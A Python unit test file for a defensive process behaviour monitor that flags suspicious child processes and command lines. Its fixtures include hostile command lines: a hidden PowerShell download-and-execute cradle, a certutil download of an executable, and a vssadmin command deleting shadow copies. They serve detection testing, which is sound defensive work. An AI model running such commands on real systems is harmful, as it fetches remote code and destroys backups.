"""Tests for the process behaviour monitor."""

from __future__ import annotations

import unittest

from aegis.behavior import (
    BehaviorEvent,
    BehaviorMonitor,
    ProcessRecord,
    evaluate_process_record,
    summarize_behavior,
)


def record(pid: int, name: str, command: str = "", ppid: int = 1, path: str = "") -> ProcessRecord:
    return ProcessRecord(
        pid=pid,
        ppid=ppid,
        name=name,
        command=command,
        path=path,
        created=f"t{pid}",
    )


class EvaluateProcessTests(unittest.TestCase):
    def test_clean_process(self) -> None:
        event = evaluate_process_record(record(10, "notepad.exe", "notepad.exe a.txt"))
        self.assertEqual(event.verdict, "clean")
        self.assertFalse(event.suspicious)

    def test_office_spawns_powershell(self) -> None:
        item = record(
            11,
            "powershell.exe",
            "powershell -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://x/y')",
        )
        event = evaluate_process_record(item, parent_name="WINWORD.EXE")
        self.assertIn("BEH-OFFICE-SHELL", [hit.rule_id for hit in event.hits])
        self.assertTrue(event.suspicious)

    def test_browser_spawns_cmd(self) -> None:
        event = evaluate_process_record(
            record(12, "cmd.exe", "cmd.exe /c whoami"),
            parent_name="chrome.exe",
        )
        self.assertIn("BEH-BROWSER-SHELL", [hit.rule_id for hit in event.hits])
        self.assertIn(event.verdict, ("suspicious", "malicious"))

    def test_shadow_copy_command(self) -> None:
        event = evaluate_process_record(
            record(13, "vssadmin.exe", "vssadmin delete shadows /all /quiet")
        )
        self.assertEqual(event.verdict, "malicious")
        self.assertTrue(event.top_hit())

    def test_event_to_dict(self) -> None:
        event: BehaviorEvent = evaluate_process_record(
            record(14, "certutil.exe", "certutil -urlcache -f http://x/a.exe a.exe")
        )
        data = event.to_dict()
        self.assertEqual(data["pid"], 14)
        self.assertIn("hits", data)
        self.assertTrue(data["title"])

    def test_summary(self) -> None:
        events = [
            evaluate_process_record(record(1, "notepad.exe")),
            evaluate_process_record(
                record(2, "vssadmin.exe", "vssadmin delete shadows /all")
            ),
        ]
        counts = summarize_behavior(events)
        self.assertEqual(counts["clean"], 1)
        self.assertEqual(counts["malicious"], 1)


class BehaviorMonitorTests(unittest.TestCase):
    def test_baseline_then_new_process(self) -> None:
        state = {"records": [record(1, "notepad.exe")]}
        alerts = []
        monitor = BehaviorMonitor(
            interval=60,
            collector=lambda: list(state["records"]),
            on_event=alerts.append,
        )
        self.assertEqual(monitor.poll_once(), [])  # baseline
        state["records"].append(
            record(2, "vssadmin.exe", "vssadmin delete shadows /all /quiet")
        )
        events = monitor.poll_once()
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].pid, 2)
        self.assertEqual(len(alerts), 1)
        self.assertEqual(monitor.events_seen, 1)
        # The same process is not reported twice.
        self.assertEqual(monitor.poll_once(), [])

    def test_scan_current_reports_existing_threat(self) -> None:
        monitor = BehaviorMonitor(
            interval=60,
            collector=lambda: [
                record(3, "vssadmin.exe", "vssadmin delete shadows /all /quiet")
            ],
        )
        events = monitor.scan_current()
        self.assertEqual(len(events), 1)
        self.assertTrue(events[0].suspicious)
        self.assertEqual(monitor.stats()["events"], 1)

    def test_collector_failure_is_soft(self) -> None:
        def broken() -> list[ProcessRecord]:
            raise OSError("no wmi")

        monitor = BehaviorMonitor(interval=60, collector=broken)
        self.assertEqual(monitor.poll_once(), [])
        self.assertIn("wmi", monitor.last_error)


if __name__ == "__main__":
    unittest.main()
